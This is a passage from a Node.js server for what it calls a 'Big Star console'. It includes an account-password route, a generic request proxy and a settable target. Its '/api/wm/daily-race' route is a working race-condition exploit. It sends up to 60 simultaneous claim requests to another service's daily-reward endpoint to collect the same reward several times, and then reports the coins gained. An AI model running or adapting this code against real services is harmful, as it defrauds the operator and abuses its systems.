      const b = await readBody(req);
      if (b.confirm !== 'SET') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "SET".' });
      const pw = String(b.password || '').trim();
      if (pw.length < 6) return send(400, { ok: false, code: 'weak_password', message: 'That password looks too short.' });
      const account = wmAccounts[0];
      if (!account) return send(400, { ok: false, code: 'wm_account_missing', message: 'Add an account first.' });
      account.password = pw;
      WM_PASSWORD = pw;
      wmSaveAccounts();
      try { writeFileSync(join(__dirname, '.wm-password'), pw + '\n', { mode: 0o600 }); } catch {}
      return send(200, { ok: true, configured: true, message: 'Password updated for ' + account.email + '.' });
    }

    if (route === '/api/wm/daily-race') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'RACE') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "RACE".' });
      const workers = Math.min(30, Math.max(1, Math.trunc(Number(b.workers) || 10)));
      const multiplier = Math.min(5, Math.max(1, Math.trunc(Number(b.multiplier) || 1)));
      const total = Math.min(60, workers * multiplier);
      if (wmRaceBusy) return send(429, { ok: false, code: 'busy', message: 'A race is already running.' });
      wmRaceBusy = true;
      try {
        const { token, user, account } = await wmLoginById(b.accountId || '');
        const status = await wmDailyStatus(token);
        if (!status) return send(502, { ok: false, code: 'wm_status_failed', message: 'WM did not return daily status.' });
        if (!status.canClaim) {
          return send(409, {
            ok: false, code: 'already_claimed',
            message: 'Already claimed today for ' + (account.label || user.username) + '. The next reset is at 00:00 UTC.',
            account: { id: account.id, label: account.label, shortId: user.shortId, username: user.username },
            day: status.currentDay,
            lastClaimedAt: status.lastClaimedAt || null,
            nextClaimAvailableAt: status.nextClaimAvailableAt || null,
            totalClaims: status.totalClaims ?? null,
          });
        }
        const reward = (status.rewards || []).find(r => r.day === status.currentDay) || null;
        const beforeWallet = await wmWallet(token);
        const coinsBefore = Number(beforeWallet.coins) || 0;
        const start = Date.now();
        const results = await Promise.all(Array.from({ length: total }, async (_, i) => {
          const r = await wmRequest('/api/daily-rewards/claim', { method: 'POST', body: {}, token });
          const body = r.body || {};
          return {
            i,
            status: r.status,
            ok: r.status === 200 && !!body.success,
            code: body.code || null,
            message: body.message || null,
            claimedDay: body.data && body.data.claimedDay || null,
          };
        }));
        const afterWallet = await wmWallet(token);
        const coinsAfter = Number(afterWallet.coins) || 0;
        const successes = results.filter(x => x.ok).length;
        const movements = (afterWallet.movements || [])
          .filter(m => m.type === 'DAILY_REWARD' && new Date(m.createdAt).getTime() >= start - 5000)
          .slice(0, 20);
        return send(200, {
          ok: true,
          account: { id: account.id, label: account.label, shortId: user.shortId, username: user.username },
          day: status.currentDay,
          rewardAmount: reward ? reward.amount : null,
          workers, multiplier, totalRequests: total,
          successes, failures: total - successes,
          coinsBefore, coinsAfter,
          gained: coinsAfter - coinsBefore,
          effectiveMultiplier: successes,
          results, movements,
        });
      } catch (e) {
        return send(e.code === 'wm_password_missing' ? 503 : (e.code === 'wm_account_missing' ? 400 : 502), {
          ok: false, code: e.code || 'wm_error', message: e.message,
        });
      } finally {
        wmRaceBusy = false;
      }
    }

    // ---------- generic proxy (any endpoint, any method) ----------
    if (route === '/api/proxy') {
      const b = await readBody(req);
      const path = b.path || url.searchParams.get('path');
      if (!path) return send(400, { error: 'path required' });
      let form, body;
      if (typeof b.body === 'string' && b.body !== '') { form = b.body; }
      else if (b.body !== undefined && b.body !== null) { body = b.body; }
      const r = await forward(path, {
        method: b.method || 'GET',
        body,
        form,
        auth: b.auth || 'static',
        cookie: !!b.cookie,
      });
      return send(r.status, r.body);
    }

    if (route === '/api/target') {
      if (req.method === 'POST') {
        const b = await readBody(req);
        if (!setTarget(b.base)) return send(400, { error: 'invalid base' });
      }
      return send(200, { baseUrl: TARGET, domains: DOMAINS });
    }

    return send(404, { error: 'not found' });
  } catch (e) {
    return send(500, { error: String(e) });
  }
});

function readRaw(req) {
  return new Promise((resolve) => {
    let data = '';
    req.on('data', (c) => (data += c));
    req.on('end', () => resolve(data));
  });
}

function readBody(req) {
  return new Promise((resolve) => {
    let data = '';
    req.on('data', (c) => (data += c));
    req.on('end', () => {
      try { resolve(JSON.parse(data || '{}')); } catch { resolve({}); }
    });
  });
}

server.listen(PORT, HOST, () => {
  console.log(`Big Star console listening on http://${HOST}:${PORT}`);
  console.log(`target: ${CONFIG.baseUrl}`);
  console.log(`auth user: ${AUTH_USER}${process.env.CONSOLE_PASS ? '' : ' (password from .console-password)'}`);
});
